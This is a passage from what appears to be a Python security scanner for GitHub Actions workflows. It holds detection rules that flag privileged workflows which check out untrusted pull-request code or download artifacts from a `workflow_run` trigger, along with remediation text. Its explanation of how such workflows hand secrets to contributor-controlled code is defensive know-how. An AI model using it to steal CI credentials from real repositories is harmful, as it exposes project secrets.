                "with the base repository's token and secrets. Every later "
                "step that builds, installs or tests the checked-out tree "
                "executes contributor-controlled code with those credentials."
            ),
            severity=Severity.CRITICAL,
            category=Category.PIPELINE_INTEGRITY,
            location=f"jobs.{job.id}.steps[{index}]",
            evidence=evidence[:200],
            remediation=(
                "Split the work in two. Build and test the PR in a "
                "`pull_request` workflow (read-only token, no secrets), then "
                "do the privileged part (comment, label, publish) in a "
                "separate workflow that never checks out or runs the PR's "
                "code. If the privileged workflow must read PR files, check "
                "them out into a separate directory and treat them as data."
            ),
            compliance=compliance,
        ))

    for job in wf.jobs:
        for i, step in enumerate(job.steps):
            if step.uses and "actions/checkout" in step.uses.lower():
                for key in ("ref", "repository"):
                    value = step.with_inputs.get(key)
                    if isinstance(value, str) and _UNTRUSTED_REF_RE.search(
                        _normalise_expr(value)
                    ):
                        emit(job, i, f"uses: {step.uses}, {key}: {value}")
                        break
            elif isinstance(step.run, str):
                for line in step.script_lines():
                    if _UNTRUSTED_FETCH_RE.search(line):
                        emit(job, i, line.strip())
                        break

    return findings


# ---------------------------------------------------------------------------
# GHA-PIPE-005: workflow_run trigger
# ---------------------------------------------------------------------------

_ARTIFACT_DOWNLOAD_RE = re.compile(r"download-artifact", re.I)
_ARTIFACT_DOWNLOAD_CLI_RE = re.compile(r"\bgh\s+run\s+download\b", re.I)


def rule_gha_pipe_005(wf: Workflow) -> List[Finding]:
    """GHA-PIPE-005: workflow triggers on `workflow_run`.

    A `workflow_run` workflow runs in the base repository with a write
    token and secrets, after another workflow finishes. If the upstream
    workflow can be started by a fork pull request, everything it produced
    (artifacts, branch name, commit message) is attacker-controlled input
    to this privileged one. Downloading and then using the upstream run's
    artifacts is the usual way this goes wrong.
    """
    findings: List[Finding] = []
    compliance = ComplianceMapping(
        iso_27001=list(controls.PRIVILEGED_TRIGGER.iso),
        soc2=["CC6.1", "CC6.6"],
        nist=list(controls.PRIVILEGED_TRIGGER.nist),
    )

    if not wf.has_event("workflow_run"):
        return findings

    downloads: List[str] = []
    for job in wf.jobs:
        for i, step in enumerate(job.steps):
            if step.uses and _ARTIFACT_DOWNLOAD_RE.search(step.uses):
                downloads.append(f"jobs.{job.id}.steps[{i}]")
            elif isinstance(step.run, str) and _ARTIFACT_DOWNLOAD_CLI_RE.search(step.run):
                downloads.append(f"jobs.{job.id}.steps[{i}]")

    if downloads:
        detail = (
            "This workflow also downloads artifacts from the triggering run "
            f"({', '.join(downloads)}). Their contents are whatever the "
            "upstream run produced, so treat them as untrusted: never "
            "execute them, and validate anything read from them."
        )
        evidence = f"on: workflow_run; artifact download at {downloads[0]}"
    else:
        detail = "No artifact download from the triggering run was detected."
        evidence = "on: contains workflow_run"

    findings.append(Finding(
        id=_finding_id("GHA-PIPE-005"),
        rule_id="GHA-PIPE-005",
        name="Privileged workflow_run Trigger",
        description=(
            "Workflow triggers on `workflow_run`, which runs in the base "
            "repository with a write token and secrets once another workflow "
            "completes. If that upstream workflow accepts fork pull requests, "
            "its outputs are attacker-controlled input here. " + detail
        ),
        severity=Severity.HIGH,
        category=Category.PIPELINE_INTEGRITY,
        location="on.workflow_run",
        evidence=evidence,
        remediation=(
            "Confirm the upstream workflow cannot be started from a fork, or "
            "gate every job on `github.event.workflow_run.event != "
            "'pull_request'` (or on `head_repository.full_name == "
            "github.repository`). Treat downloaded artifacts as data: extract "
            "to a scratch directory, validate the fields you read, and never "
            "run files from them. Grant the job only the permissions it needs."
        ),
        compliance=compliance,
    ))

    return findings


# ---------------------------------------------------------------------------
# Registry
# ---------------------------------------------------------------------------

GHA_RULES: List[GHARuleFunc] = [
    rule_gha_pipe_001,
    rule_gha_pipe_002,
    rule_gha_pipe_003,
    rule_gha_pipe_004,
    rule_gha_pipe_005,
    rule_gha_iam_001,
    rule_gha_iam_004,
    rule_gha_iam_005,
    rule_gha_iam_006,
    rule_gha_run_002,
    rule_gha_run_003,
    rule_gha_dep_001,
    rule_gha_sc_001,
    rule_gha_sc_002,
    rule_gha_sc_003,
]
